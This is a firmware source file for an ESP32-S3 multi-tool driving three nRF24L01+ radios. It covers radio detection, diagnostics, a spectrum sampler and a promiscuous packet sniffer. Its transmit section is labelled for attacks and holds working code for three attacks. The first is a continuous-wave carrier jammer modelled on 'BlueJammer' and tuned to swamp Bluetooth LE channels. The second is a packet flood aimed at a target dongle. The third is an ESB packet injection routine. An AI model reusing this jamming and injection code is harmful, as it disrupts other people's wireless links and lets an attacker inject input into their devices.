#include <Arduino.h>
#include <string.h>
#include <SPI.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include "esp32-hal-bt.h"
#include "radio_checks.h"
#include "esb_decode.h"
#include "apps.h"
#include "pins.h"
#include "settings.h"
#include "splash.h"
#include "ui_kit.h"

namespace {
SPIClass radioSPI(HSPI); // ESP32-S3 SPI3. The global SPI object uses SPI2.
struct RadioPins { uint8_t csn, ce; };
constexpr RadioPins radios[] = {
    {PIN_NRF1_CSN, PIN_NRF1_CE},
    {PIN_NRF2_CSN, PIN_NRF2_CE},
    {PIN_NRF3_CSN, PIN_NRF3_CE},
};

bool wifiOk, bleOk, busReady, detected[3], slow[3];
bool expected[3];        // modules present at boot: the ones a dropout matters for
char radioFault[32] = ""; // persistent "up top" note while a module is missing
uint32_t lastWatch = 0;
}

// Deselect every peripheral before the first display or storage transfer.
void prepareSpiPins() {
  pinMode(PIN_SD_CS, OUTPUT);
  digitalWrite(PIN_SD_CS, HIGH);
  pinMode(PIN_TFT_CS, OUTPUT);
  digitalWrite(PIN_TFT_CS, HIGH);
  for (const auto &radio : radios) {
    pinMode(radio.ce, OUTPUT);
    digitalWrite(radio.ce, LOW);
    pinMode(radio.csn, OUTPUT);
    digitalWrite(radio.csn, HIGH);
  }
}

// NRF24L01+: write a distinctive value to SETUP_AW and read it back, then
// restore the previous setting. A floating/shared MISO can read 0x00 or 0xFF, which
// a single register read would mistake for a radio.
static bool nrfProbe(uint8_t csn, uint32_t hz) {
  delay(2);
  auto xfer = [&](uint8_t cmd, uint8_t val) {
    radioSPI.beginTransaction(SPISettings(hz, MSBFIRST, SPI_MODE0));
    digitalWrite(csn, LOW);
    radioSPI.transfer(cmd);
    uint8_t r = radioSPI.transfer(val);
    digitalWrite(csn, HIGH);
    radioSPI.endTransaction();
    return r;
  };
  const uint8_t SETUP_AW = 0x03, W_REG = 0x20, R_REG = 0x00;
  const uint8_t previous = xfer(R_REG | SETUP_AW, 0xFF);
  xfer(W_REG | SETUP_AW, 0x01);
  const uint8_t a = xfer(R_REG | SETUP_AW, 0xFF);
  xfer(W_REG | SETUP_AW, 0x03);
  const uint8_t b = xfer(R_REG | SETUP_AW, 0xFF);
  if (previous == 1 || previous == 2) xfer(W_REG | SETUP_AW, previous);
  const bool ok = a == 1 && b == 3;
  if (!ok) Serial.printf("NRF24 CSN=%u %lu Hz: read %02X/%02X, expected 01/03\r\n",
                         unsigned(csn), (unsigned long)hz, unsigned(a), unsigned(b));
  return ok;
}

static void checkExternal(bool boot) {
  busReady = radioSPI.begin(PIN_NRF_SCK, PIN_NRF_MISO, PIN_NRF_MOSI, -1);
  Serial.printf("NRF24 SPI3: %s SCK=%d MOSI=%d MISO=%d\r\n", busReady ? "ready" : "failed",
                PIN_NRF_SCK, PIN_NRF_MOSI, PIN_NRF_MISO);
  for (int i = 0; i < 3; ++i) {
    char label[16];
    snprintf(label, sizeof label, "NRF24 #%d", i + 1);
    if (boot) bootStep(label, "probing");
    detected[i] = busReady && nrfProbe(radios[i].csn, 4000000);
    slow[i] = busReady && !detected[i] && nrfProbe(radios[i].csn, 1000000);
    detected[i] |= slow[i];
    if (boot) expected[i] = detected[i]; // baseline: watch for these dropping out
    const char *result = !busReady ? "SPI3 init failed" : detected[i] ? "detected" : "not connected";
    if (boot) bootStepDone(!busReady ? BootState::Fail : detected[i] ? BootState::Ok : BootState::NotConnected, result);
    else Serial.printf("%s: %s\r\n", label, result);
  }
}

void checkRadios(bool boot) {
  if (boot) bootStep("WiFi radio", "starting");
  uint8_t mac[6] = {};
  wifiOk = WiFi.mode(WIFI_STA) && esp_wifi_get_mac(WIFI_IF_STA, mac) == ESP_OK;
  WiFi.mode(WIFI_OFF);
  if (boot) {
    char buf[32];
    snprintf(buf, sizeof buf, "MAC ..%02X:%02X:%02X", mac[3], mac[4], mac[5]);
    bootStepDone(wifiOk ? BootState::Ok : BootState::Fail, wifiOk ? buf : "init failed");
    bootStep("Bluetooth", "starting");
  }
  bleOk = btStarted() || btStart();
  if (bleOk) btStop();
  if (boot) bootStepDone(bleOk ? BootState::Ok : BootState::Fail, bleOk ? "controller ok" : "init failed");
  else Serial.printf("radio check: WiFi=%d BLE=%d\r\n", wifiOk, bleOk);
  checkExternal(boot);
}

// Called once per loop while awake. Re-probes the nRF24 modules on a slow
// cadence, but only when the SPI3 radios are idle, so it cannot disturb an
// active sniffer or transmitter. Updates detected[] (so a reconnect is picked
// up too) and surfaces changes up top.
void radioWatchTick() {
  const uint32_t now = millis();
  if (now - lastWatch < 4000) return;
  lastWatch = now;
  if (!busReady || rx24::busy()) return; // never touch the bus mid-operation
  bool changed = false;
  int lost = -1, back = -1;
  for (int i = 0; i < 3; ++i) {
    const bool present = nrfProbe(radios[i].csn, 4000000) ||
                         nrfProbe(radios[i].csn, 1000000);
    if (present != detected[i]) {
      detected[i] = present;
      changed = true;
      if (expected[i]) { if (present) back = i; else lost = i; }
    }
  }
  if (!changed) return;
  int miss = 0, first = -1;
  for (int i = 0; i < 3; ++i)
    if (expected[i] && !detected[i]) { ++miss; if (first < 0) first = i; }
  if (!miss) radioFault[0] = 0;
  else if (miss == 1) snprintf(radioFault, sizeof radioFault, "NRF24 #%d offline", first + 1);
  else snprintf(radioFault, sizeof radioFault, "%d NRF24s offline", miss);
  char msg[32];
  if (lost >= 0) snprintf(msg, sizeof msg, "NRF24 #%d disconnected", lost + 1);
  else if (back >= 0) snprintf(msg, sizeof msg, "NRF24 #%d reconnected", back + 1);
  else msg[0] = 0;
  if (msg[0]) uiSystemNotice(msg);
}

const char *radioFaultText() { return radioFault[0] ? radioFault : nullptr; }

namespace {
void draw() {
  const auto &p = kit::pal();
  const bool light = settings.mode == MODE_LIGHT;
  const uint16_t good = rd::hex(light ? 0x007A41 : 0x45EF91);
  const uint16_t bad = rd::hex(light ? 0xB71E32 : 0xFF657D);
  const int passed = wifiOk + bleOk + detected[0] + detected[1] + detected[2];
  char summary[36];
  snprintf(summary, sizeof summary, "%d of 5 checks passed", passed);
  kit::header("Radios", summary);
  const bool active[] = {WiFi.getMode() != WIFI_OFF, btStarted()};
  for (int i = 0; i < 5; ++i) {
    const bool onboard = i < 2;
    const bool ok = i == 0 ? wifiOk : i == 1 ? bleOk : detected[i - 2];
    const char *status = !ok ? (!onboard && !busReady ? "Bus error" : "Offline") :
                         !onboard ? "Online" : active[i] ? "Active" : "Idle";
    char name[20], detail[36];
    if (onboard) {
      snprintf(name, sizeof name, "%s", i ? "Bluetooth LE" : "WiFi");
      snprintf(detail, sizeof detail, "ESP32-S3  /  %s", ok ? "Controller OK" : "Init failed");
    } else {
      const auto &r = radios[i - 2];
      snprintf(name, sizeof name, "NRF24 #%d", i - 1);
      snprintf(detail, sizeof detail, "%s  /  CE %u  /  CSN %u", slow[i - 2] ? "1 MHz" : "SPI3", unsigned(r.ce), unsigned(r.csn));
    }
    const int y = kit::contentTop() + i * 67;
    const uint16_t tint = ok ? good : bad;
    rd::fillRoundRect(12, y, 296, 61, 12, p.surf);
    if (light) rd::strokeRoundRect(12, y, 296, 61, 12, 1, p.border);
    rd::text(kit::fBody(), 26, y + 8, name, p.text);
    rd::text(kit::fSmall(), 26, y + 35, detail, p.text2);
    rd::fillCircle(284 - rd::textWidth(kit::fSmall(), status), y + 30, 3, tint);
    rd::textRight(kit::fSmall(), 294, y + 23, status, tint);
  }
  kit::footer(nullptr, "recheck", true);
}

void recheck() {
  checkRadios(false);
  uiSystemNotice("Check complete");
}
}

const AppSpec RADIOS_APP = {[] { checkExternal(false); }, nullptr, draw, nullptr, nullptr, recheck};

// Receive path. The CW carrier TX path is added below for attacks.
namespace rx24 {
namespace {
constexpr uint8_t CONFIG = 0, EN_AA = 1, EN_RXADDR = 2, AW = 3, CH = 5,
                  RF_SETUP = 6, STATUS = 7, RPD = 9,
                  RX_ADDR_P0 = 0x0A, RX_PW_P0 = 0x11, FIFO_STATUS = 0x17;
constexpr uint8_t RX_ON = 0x0F, RX_OFF = 0x0D; // CRC16, PRIM_RX always set
// Promiscuous RX: PWR_UP | PRIM_RX, hardware CRC off (software validates).
constexpr uint8_t RX_PROMISC = 0x03;
constexpr uint8_t SYNC[2] = {0x00, 0xAA}; // 2-byte sync, MSByte preamble-like
int used[3], count, cursor, rotation;
uint8_t sniffCh, sniffRate;
bool sniffListening;
uint32_t sniffSince;

void beginCommand(int i, uint8_t cmd) {
  radioSPI.beginTransaction(SPISettings(slow[i] ? 1000000 : 4000000, MSBFIRST, SPI_MODE0));
  digitalWrite(radios[i].csn, LOW);
  radioSPI.transfer(cmd);
}
void finishCommand(int i) {
  digitalWrite(radios[i].csn, HIGH);
  radioSPI.endTransaction();
}
uint8_t reg(int i, uint8_t addr) {
  beginCommand(i, addr);
  const auto value = radioSPI.transfer(0xFF);
  finishCommand(i);
  return value;
}
void setReg(int i, uint8_t addr, uint8_t value) {
  beginCommand(i, 0x20 | addr);
  radioSPI.transfer(value);
  finishCommand(i);
}

void writeBuf(int i, uint8_t addr, const uint8_t *data, uint8_t len) {
  beginCommand(i, 0x20 | addr);
  for (uint8_t b = 0; b < len; ++b) radioSPI.transfer(data[b]);
  finishCommand(i);
}

void powerDown(int i) {
  digitalWrite(radios[i].ce, LOW);
  setReg(i, CONFIG, RX_OFF);
  beginCommand(i, 0xE2); // FLUSH_RX
  finishCommand(i);
  setReg(i, STATUS, 0x40);
}
}

void stop() {
  for (int k = 0; k < count; ++k) powerDown(used[k]);
  count = 0;
}

bool busy() { return count > 0; }

// --- Transmit side: continuous-wave carrier (attacks) ---------------------
// Register order and values mirror the recovered ESP32-BlueJammer firmware:
// auto-ack/retries off, 1 Mbps, max PA, then CONT_WAVE|PLL_LOCK after the
// PLL has been powered and locked. CE stays high between channel writes, so
// a retune produces the same chirp the original uses while sweeping.
int startCarrierTx() {
  stop();
  checkExternal(false);
  cursor = rotation = 0;
  for (int i = 0; i < 3; ++i) {
    if (!detected[i]) continue;
    powerDown(i);
    setReg(i, EN_AA, 0x00);
    setReg(i, EN_RXADDR, 0x00);
    setReg(i, AW, 0x03);
    setReg(i, 0x04, 0x00);   // SETUP_RETR: no retransmit
    setReg(i, 0x1C, 0x00);   // DYNPD
    setReg(i, 0x1D, 0x00);   // FEATURE
    setReg(i, STATUS, 0x70);
    beginCommand(i, 0x20 | 0x10); // TX_ADDR = FF FF FF FF FF
    for (int b = 0; b < 5; ++b) radioSPI.transfer(0xFF);
    finishCommand(i);
    setReg(i, RF_SETUP, 0x07); // 1 Mbps, RF_PWR=11 (max), SI24R1 bit
    setReg(i, CONFIG, 0x02);   // PWR_UP=1, PRIM_RX=0, CRC off
    delayMicroseconds(5000);   // Tpd2stby / PLL lock
    setReg(i, RF_SETUP, 0x97); // CONT_WAVE | PLL_LOCK | 1 Mbps | max PA
    setReg(i, CH, 0);
    digitalWrite(radios[i].ce, HIGH);
    Serial.printf("nrf tx %d: CONFIG=%02X RF_SETUP=%02X CH=%u\n",
                  i, reg(i, CONFIG), reg(i, RF_SETUP), reg(i, CH));
    used[count++] = i;
  }
  delay(2);
  Serial.printf("rx24: %d transmitters, CW\n", count);
  return count;
}

void setCarrierChannel(int radio, uint8_t channel, bool chirp) {
  if (radio < 0 || radio > 2 || !detected[radio]) return;
  if (channel > 125) channel = 125;
  if (chirp) {
    setReg(radio, CH, channel);        // CE stays high: swept carrier
  } else {
    digitalWrite(radios[radio].ce, LOW);
    setReg(radio, CH, channel);
    delayMicroseconds(130);            // let the PLL settle to a clean tone
    digitalWrite(radios[radio].ce, HIGH);
  }
}

// RF_SETUP for CW at 2 Mbps: CONT_WAVE | PLL_LOCK | RF_DR_HIGH | max PA.
// The nRF24 CW path ignores packet data, but the data-rate bit still sets the
// GFSK filter width, so 2 Mbps puts more energy across a 2 MHz BLE channel.
void setCarrierRate2M() {
  for (int i = 0; i < count; ++i) setReg(used[i], RF_SETUP, 0x9F);
  if (count) Serial.printf("nrf tx: 2M CW radio %d RF_SETUP=%02X\n", used[0], reg(used[0], RF_SETUP));
}

void setCarrierRate1M() {
  for (int i = 0; i < count; ++i) {
    setReg(used[i], RF_SETUP, 0x97);   // CONT_WAVE|PLL_LOCK|1M|PA=11 (max)
    Serial.printf("nrf tx: radio %d RF_SETUP=%02X (PA max)\n", used[i], reg(used[i], RF_SETUP));
  }
}

void stopCarrierTx() { stop(); }

int carrierRadio(int slot) { return slot >= 0 && slot < count ? used[slot] : -1; }


// Normal ESB packet transmitter. Auto-ack and retries are off so a flood or a
// one-shot inject cannot stall waiting for an ACK from the target dongle.
static void txConfig(int i, uint8_t channel) {
  powerDown(i);
  setReg(i, EN_AA, 0x00);
  setReg(i, EN_RXADDR, 0x01);   // pipe 0 for TX_ADDR/RX_ADDR_P0 mirror
  setReg(i, AW, 0x03);          // 5-byte address
  setReg(i, 0x04, 0x00);        // SETUP_RETR
  setReg(i, 0x1C, 0x00);
  setReg(i, 0x1D, 0x00);
  setReg(i, STATUS, 0x70);
  setReg(i, RF_SETUP, 0x07);    // 1 Mbps, max PA
  setReg(i, CH, channel);
  setReg(i, CONFIG, 0x0E);      // PWR_UP, TX, CRC 2-byte, no RX
  delayMicroseconds(5000);
}

int startPacketFlood(int radio, uint8_t channel, const uint8_t *payload, uint8_t len) {
  if (radio < 0 || radio > 2 || !detected[radio]) return 0;
  if (channel > 125) channel = 125;
  if (len > 32) len = 32;
  txConfig(radio, channel);
  const uint8_t ff[5] = {0xFF,0xFF,0xFF,0xFF,0xFF};
  writeBuf(radio, 0x10, ff, 5); // TX_ADDR
  beginCommand(radio, 0xA0);    // W_TX_PAYLOAD
  for (uint8_t b = 0; b < len; ++b) radioSPI.transfer(payload ? payload[b] : 0xFF);
  finishCommand(radio);
  beginCommand(radio, 0xE3);    // REUSE_TX_PL: repeat without the MCU
  finishCommand(radio);
  digitalWrite(radios[radio].ce, HIGH);
  Serial.printf("rx24: packet flood on radio %d ch%u\n", radio, channel);
  return 1;
}

void stopPacketFlood() {
  for (int i = 0; i < 3; ++i) powerDown(i);
}

bool sendEsb(int radio, uint8_t channel, const uint8_t addr[5],
             const uint8_t *payload, uint8_t len) {
  if (radio < 0 || radio > 2 || !detected[radio] || !addr) return false;
  if (channel > 125) channel = 125;
  if (len > 32) len = 32;
  txConfig(radio, channel);
  writeBuf(radio, 0x10, addr, 5); // TX_ADDR
  writeBuf(radio, 0x0A, addr, 5); // RX_ADDR_P0 (auto-ack mirror; AA is off)
  setReg(radio, 0x11, len);       // RX_PW_P0
  beginCommand(radio, 0xE1);       // FLUSH_TX
  finishCommand(radio);
  setReg(radio, STATUS, 0x70);
  beginCommand(radio, 0xA0);       // W_TX_PAYLOAD
  for (uint8_t b = 0; b < len; ++b) radioSPI.transfer(payload ? payload[b] : 0);
  finishCommand(radio);
  digitalWrite(radios[radio].ce, HIGH);
  delayMicroseconds(12);
  digitalWrite(radios[radio].ce, LOW);
  delayMicroseconds(120);
  setReg(radio, STATUS, 0x70);
  beginCommand(radio, 0xE1);
  finishCommand(radio);
  return true;
}

// Diagnostics loopback. One radio transmits a fixed 4-byte packet while the
// other detected radios listen on the same address/channel; auto-ack is off so
// every listener hears the same broadcast. We fire several bursts into each
// receiver's FIFO, then read it back and compare. 2-byte CRC and 1 Mbps on both
// sides match the normal packet path, so a healthy module always passes.
int selfTest(bool present[3], bool heard[3][3]) {
  stop();
  checkExternal(false); // refresh detected[] before probing links
  int found = 0;
  for (int i = 0; i < 3; ++i) {
    present[i] = detected[i];
    if (detected[i]) ++found;
    for (int j = 0; j < 3; ++j) heard[i][j] = false;
  }
  if (found < 2) { stop(); return found; } // need a sender and a listener

  const uint8_t ADDR[5] = {0xC2, 0xC2, 0xC2, 0xC2, 0xC2};
  const uint8_t CHAN = 76;                 // a quiet default test channel
  const uint8_t PAY[4] = {'S', 'K', 'B', '!'};

  for (int t = 0; t < 3; ++t) {
    if (!detected[t]) continue;
    // Arm every other detected radio as a receiver on the shared pipe.
    for (int r = 0; r < 3; ++r) {
      if (r == t || !detected[r]) continue;
      powerDown(r);
      setReg(r, EN_AA, 0);
      setReg(r, EN_RXADDR, 1);           // pipe 0 only
      setReg(r, AW, 3);                  // 5-byte address
      setReg(r, RF_SETUP, 0x06);         // 1 Mbps, max PA
      setReg(r, CH, CHAN);
      writeBuf(r, RX_ADDR_P0, ADDR, 5);
      setReg(r, RX_PW_P0, sizeof PAY);
      beginCommand(r, 0xE2);             // FLUSH_RX
      finishCommand(r);
      setReg(r, STATUS, 0x70);
      setReg(r, CONFIG, RX_ON);          // PWR_UP | PRIM_RX | 2-byte CRC
      digitalWrite(radios[r].ce, HIGH);
    }
    delay(5); // Tstby2a + RX settle

    // Transmit a handful of identical bursts from radio t.
    txConfig(t, CHAN);
    writeBuf(t, 0x10, ADDR, 5);          // TX_ADDR
    for (int rep = 0; rep < 8; ++rep) {
      beginCommand(t, 0xE1);             // FLUSH_TX
      finishCommand(t);
      setReg(t, STATUS, 0x70);
      beginCommand(t, 0xA0);             // W_TX_PAYLOAD
      for (uint8_t b = 0; b < sizeof PAY; ++b) radioSPI.transfer(PAY[b]);
      finishCommand(t);
      digitalWrite(radios[t].ce, HIGH);
      delayMicroseconds(15);
      digitalWrite(radios[t].ce, LOW);
      delayMicroseconds(400);            // on-air time + receiver capture
    }

    // Drain each receiver's FIFO and look for our payload.
    for (int r = 0; r < 3; ++r) {
      if (r == t || !detected[r]) continue;
      digitalWrite(radios[r].ce, LOW);
      for (int n = 0; n < 3 && !(reg(r, FIFO_STATUS) & 1); ++n) {
        uint8_t buf[sizeof PAY];
        beginCommand(r, 0x61);           // R_RX_PAYLOAD
        for (auto &b : buf) b = radioSPI.transfer(0xFF);
        finishCommand(r);
        setReg(r, STATUS, 0x40);
        if (memcmp(buf, PAY, sizeof PAY) == 0) heard[t][r] = true;
      }
      powerDown(r);
    }
    powerDown(t);
  }
  stop();
  Serial.printf("rx24 selfTest: %d present\n", found);
  return found;
}

int start() {
  stop();
  checkExternal(false);
  cursor = rotation = 0;
  for (int i = 0; i < 3; ++i) {
    if (!detected[i]) continue;
    powerDown(i);
    setReg(i, EN_AA, 0);
    setReg(i, EN_RXADDR, 0);
    setReg(i, AW, 3);
    setReg(i, RF_SETUP, 0x06); // 1 Mbps
    setReg(i, CH, 0);
    setReg(i, CONFIG, RX_ON);
    if (reg(i, CONFIG) != RX_ON || reg(i, EN_AA) != 0 || reg(i, CH) != 0 ||
        reg(i, EN_RXADDR) != 0) {
      powerDown(i);
      continue;
    }
    used[count++] = i;
  }
  delay(2);
  Serial.printf("rx24: %d receivers, energy only\n", count);
  return count;
}

// A bounded slice per UI loop. Each receiver covers a different part of the band.
void sample(uint16_t *hits, uint16_t *counts, HitHandler onHit) {
  if (!count) return;
  const int stride = channels / count;
  for (int step = 0; step < 4; ++step) {
    for (int k = 0; k < count; ++k) {
      const int i = used[(k + rotation) % count];
      setReg(i, CH, cursor + k * stride);
      digitalWrite(radios[i].ce, HIGH);
    }
    delayMicroseconds(200); // RX settling plus detector integration
    for (int k = 0; k < count; ++k) {
      const int i = used[(k + rotation) % count], ch = cursor + k * stride;
      digitalWrite(radios[i].ce, LOW);
      const uint8_t value = reg(i, RPD);
      if (value <= 1 && counts[ch] < 65535) {
        if (value && onHit) onHit(ch, i, millis());
        hits[ch] += value;
        ++counts[ch];
      }
    }
    // Rotate assignments after each complete sweep for independent observations.
    if (++cursor == stride) {
      cursor = 0;
      rotation = (rotation + 1) % count;
    }
  }
}

// Pseudo-promiscuous ESB capture. Each detected receiver listens with a 2-byte
// sync and hardware CRC off; software validates every candidate (see
// esb_decode.h). Receive only: no payload is ever written and PRIM_RX stays set.
int startSniffer() {
  stop();
  checkExternal(false);
  sniffCh = 0;
  sniffRate = 2;
  sniffListening = false;
  for (int i = 0; i < 3; ++i) {
    if (!detected[i]) continue;
    powerDown(i);
    setReg(i, EN_AA, 0);
    setReg(i, EN_RXADDR, 1); // pipe 0 only
    setReg(i, AW, 0);        // 2-byte address width (locks onto the preamble)
    setReg(i, RF_SETUP, 0x0E); // 2 Mbps, max LNA/PA (RX only)
    setReg(i, CH, 0);
    beginCommand(i, 0x20 | RX_ADDR_P0);
    radioSPI.transfer(SYNC[0]);
    radioSPI.transfer(SYNC[1]);
    finishCommand(i);
    setReg(i, RX_PW_P0, 32);
    setReg(i, CONFIG, RX_PROMISC);
    if (reg(i, CONFIG) != RX_PROMISC || reg(i, EN_AA) != 0 || reg(i, AW) != 0 ||
        reg(i, EN_RXADDR) != 1 || reg(i, RX_PW_P0) != 32) {
      powerDown(i);
      continue;
    }
    used[count++] = i;
  }
  delay(2);
  Serial.printf("rx24: %d receivers, promiscuous capture\n", count);
  return count;
}

static void tuneSniffer(int k) {
  const int stride = channels / count;
  const int i = used[k], ch = sniffCh + k * stride;
  digitalWrite(radios[i].ce, LOW);
  setReg(i, RF_SETUP, sniffRate == 2 ? 0x0E : 0x06);
  setReg(i, CH, ch);
  beginCommand(i, 0xE2); // FLUSH_RX
  finishCommand(i);
  setReg(i, STATUS, 0x70); // clear RX_DR / TX_DS / MAX_RT
  digitalWrite(radios[i].ce, HIGH);
}

// Non-blocking: tune, dwell, then drain validated frames before hopping. Each
// full sweep alternates 2 Mbps and 1 Mbps to catch both common ESB rates.
void pollSniffer(FrameHandler handler) {
  if (!count) return;
  const int stride = channels / count;
  if (!sniffListening) {
    for (int k = 0; k < count; ++k) tuneSniffer(k);
    sniffListening = true;
    sniffSince = micros();
    return;
  }
  for (int k = 0; k < count; ++k) {
    const int i = used[k], ch = sniffCh + k * stride;
    for (int n = 0; n < 4 && !(reg(i, FIFO_STATUS) & 1); ++n) {
      uint8_t buf[32];
      beginCommand(i, 0x61); // R_RX_PAYLOAD
      for (auto &b : buf) b = radioSPI.transfer(0xFF);
      finishCommand(i);
      setReg(i, STATUS, 0x40);
      Frame f{};
      f.radio = i;
      f.channel = ch;
      f.rate = sniffRate;
      if (decodeFrame(buf, f)) handler(f);
    }
  }
  if (micros() - sniffSince < 6000) return;
  if (++sniffCh >= stride) {
    sniffCh = 0;
    sniffRate = sniffRate == 2 ? 1 : 2;
  }
  sniffListening = false;
}

} // namespace rx24
